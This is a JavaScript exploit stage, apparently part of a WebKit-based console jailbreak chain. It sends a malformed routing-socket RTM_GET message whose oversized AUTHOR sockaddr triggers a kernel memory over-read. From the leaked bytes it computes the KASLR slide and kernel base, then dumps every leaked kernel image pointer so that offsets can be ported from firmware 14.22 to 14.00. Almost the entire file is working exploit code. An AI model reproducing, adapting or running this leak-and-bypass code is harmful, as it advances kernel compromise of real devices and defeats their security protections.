// RVA-TRANSFER VALIDATOR (built on the proven Finding-12 RTM_GET leak).
// Question: do 14.22 RVAs transfer to the 14.00 console? We get the KASLR slide from
// the firmware-stable guard anchor (self-validating: 64KB-aligned), then for EVERY
// leaked IMAGE pointer (0xffffffff8x..) we emit its UNSLID VA = ptr - slide. Offline we
// match each unslid VA against the 14.22 kernel image: a hit on a real code/return/data
// site = that RVA transferred; a miss = drift in that region. More hits over more boots
// = confidence that a blanket 14.22-RVA port is safe for the WebKit chain.
// Pure post-pivot stage reads (no new syscalls / no new primitive). Back up payload.js first.

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

const AF_ROUTE = 17;
const SOCK_RAW = 3;
const RTM_VERSION = 5;
const RTM_GET = 4;
const RTA_DST = 0x1;
const RTA_GENMASK = 0x8;
const RTA_AUTHOR = 0x40;
const RTM_HDR = 0x98;
const RTM_SEQ_MAGIC = 0x13371337;
const MSG_DONTWAIT = 0x80;
const SO_USELOOPBACK = 0x40;
const SYS_WRITE = 0x4;
const SYS_RECVFROM = 0x1d;
const SYS_SETSOCKOPT = 0x69;
const SYS_SOCKET = 0x61;
const SYS_NANOSLEEP = 0xf0;

const GUARD_UNSLID = 0xffffffff83b5c310n;
const TEXT_BASE_UNSLID = 0xffffffff80210000n;

const SLOT_SOCKET = 1;
const SLOT_SETSOCKOPT = 2;
const SLOT_WRITE = 3;
const SLOT_RECV = 5;

let leak_state = null;

function build_rtm_get() {
  const dst_off = RTM_HDR;
  const genmask_off = dst_off + 0x10;
  const author_off = genmask_off + 0x100; // 0x1a8, past the reply write extent
  const author_len = 0xff;
  const msglen = author_off + 0x100; // 0x2a8

  const msg = malloc(msglen);
  write16(msg + 0x00, msglen);
  write8(msg + 0x02, RTM_VERSION);
  write8(msg + 0x03, RTM_GET);
  write16(msg + 0x04, 0);
  write32(msg + 0x08, 0);
  write32(msg + 0x0c, RTA_DST | RTA_GENMASK | RTA_AUTHOR);
  write32(msg + 0x14, RTM_SEQ_MAGIC);

  write8(msg + dst_off + 0x00, 0x10);
  write8(msg + dst_off + 0x01, AF_INET);
  write32(msg + dst_off + 0x04, 0x0100007f); // 127.0.0.1

  write8(msg + genmask_off + 0x00, 0xff);

  write8(msg + author_off + 0x00, author_len); // sin6_len = 0xff
  write8(msg + author_off + 0x01, AF_INET6); // sin6_family = 0x1c

  return { msg, msglen };
}

function poc_run() {
  const backing = native_context.stage.backing;
  const { msg, msglen } = build_rtm_get();
  const reply_cap = 0x800;
  const reply = malloc(reply_cap);
  const one = malloc(4);
  write32(one, 1);
  const ts = malloc(0x10);
  write64(ts + 0, 0);
  write64(ts + 8, 10000000);

  leak_state = { backing, reply_off: reply - backing, reply_cap, msglen };

  const sock = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW, 0]);
  sock.socket = true;
  const opt = poc_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, SO_USELOOPBACK, one, 4]);
  opt.fd = true;
  const wr = poc_syscall(SYS_WRITE, [0, msg, msglen]);
  wr.fd = true;
  const nap = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  const rd = poc_syscall(SYS_RECVFROM, [0, reply, reply_cap, MSG_DONTWAIT, 0, 0]);
  rd.fd = true;

  return [sock, opt, wr, nap, rd];
}

function poc_main() {
  if (!leak_state) {
    beacon('F12RVA', 'leak_state missing');
    flush_beacons();
    return;
  }
  const s = leak_state;
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const got = slot(SLOT_RECV);
  beacon('F12RVA', `fd=${slot(SLOT_SOCKET)} setsockopt=${slot(SLOT_SETSOCKOPT)} write=${slot(SLOT_WRITE)} recv=${got} (want write=0x${s.msglen.toString(16)})`);
  flush_beacons();
  if (got <= 0) return;

  const len = Math.min(got, s.reply_cap);
  const bytes = new Uint8Array(len);
  for (let i = 0; i < len; i++) bytes[i] = stage_view.getUint8(s.reply_off + i);

  // locate the echoed AUTHOR sockaddr (sa_len=0xff, family=0x1c)
  let author = -1;
  for (let i = RTM_HDR; i + 1 < len; i++) {
    if (bytes[i] === 0xff && bytes[i + 1] === 0x1c) { author = i; break; }
  }
  if (author < 0) {
    beacon('F12RVA', 'AUTHOR sockaddr not found (over-read may not have fired)');
    flush_beacons();
    return;
  }

  const hexq = (o) => {
    let t = '';
    for (let k = 7; k >= 0; k--) t += (bytes[o + k] | 0).toString(16).padStart(2, '0');
    return t;
  };
  const readq = (o) => {
    let v = 0n;
    for (let k = 7; k >= 0; k--) v = (v << 8n) | BigInt(bytes[o + k] | 0);
    return v;
  };

  // slide from the guard anchor (saved r15 at author+0xa8), self-validating 64KB-aligned
  let slide = null;
  if (author + 0xa8 + 8 <= len) {
    const r15 = readq(author + 0xa8);
    const sl = r15 - GUARD_UNSLID;
    const aligned = (sl & 0xffffn) === 0n && sl > 0n;
    if (aligned) { slide = sl; globalThis.KERNEL_SLIDE = sl; globalThis.KERNEL_BASE = TEXT_BASE_UNSLID + sl; }
    beacon('KBASE', `slide=0x${sl.toString(16)}|base=0x${(TEXT_BASE_UNSLID + sl).toString(16)}|aligned=${aligned ? 1 : 0}`);
    flush_beacons();
  }
  if (slide === null) {
    beacon('F12RVA', 'slide not aligned/missing — cannot unslide; dumping raw IMAGE ptrs only');
    flush_beacons();
  }

  // the key output: the saved return (author+0xb8) unslid = candidate route_output return RVA
  if (author + 0xb8 + 8 <= len) {
    const ret = readq(author + 0xb8);
    const unslid = slide !== null ? (ret - slide) : null;
    beacon('RVA_RET', `raw=0x${hexq(author + 0xb8)}${unslid !== null ? `|unslid=0x${unslid.toString(16)}` : ''}`);
    flush_beacons();
  }

  // dump EVERY IMAGE pointer (0xffffffff8x..) with its unslid VA for offline 14.22 matching
  let nImage = 0;
  for (let o = 0; o + 8 <= len; o += 8) {
    const V = readq(o);
    if (V < 0xffffffff80000000n) continue; // IMAGE range only (text/data KASLR)
    nImage++;
    const region = (o >= author && o < author + 0x100) ? 'auth' : 'reply';
    const unslid = slide !== null ? (V - slide) : null;
    beacon('RVA_IMG', `@0x${o.toString(16)}(${region})=0x${V.toString(16)}${unslid !== null ? `|unslid=0x${unslid.toString(16)}` : ''}`);
  }
  flush_beacons();
  beacon('RVA_IMG', `count image=${nImage} slide=${slide !== null ? '0x' + slide.toString(16) : 'none'}`);
  beacon('F12RVA', 'DONE — offline: match each RVA_IMG unslid + RVA_RET unslid against the 14.22 image (hit=transferred, miss=drift)');
  flush_beacons();
}
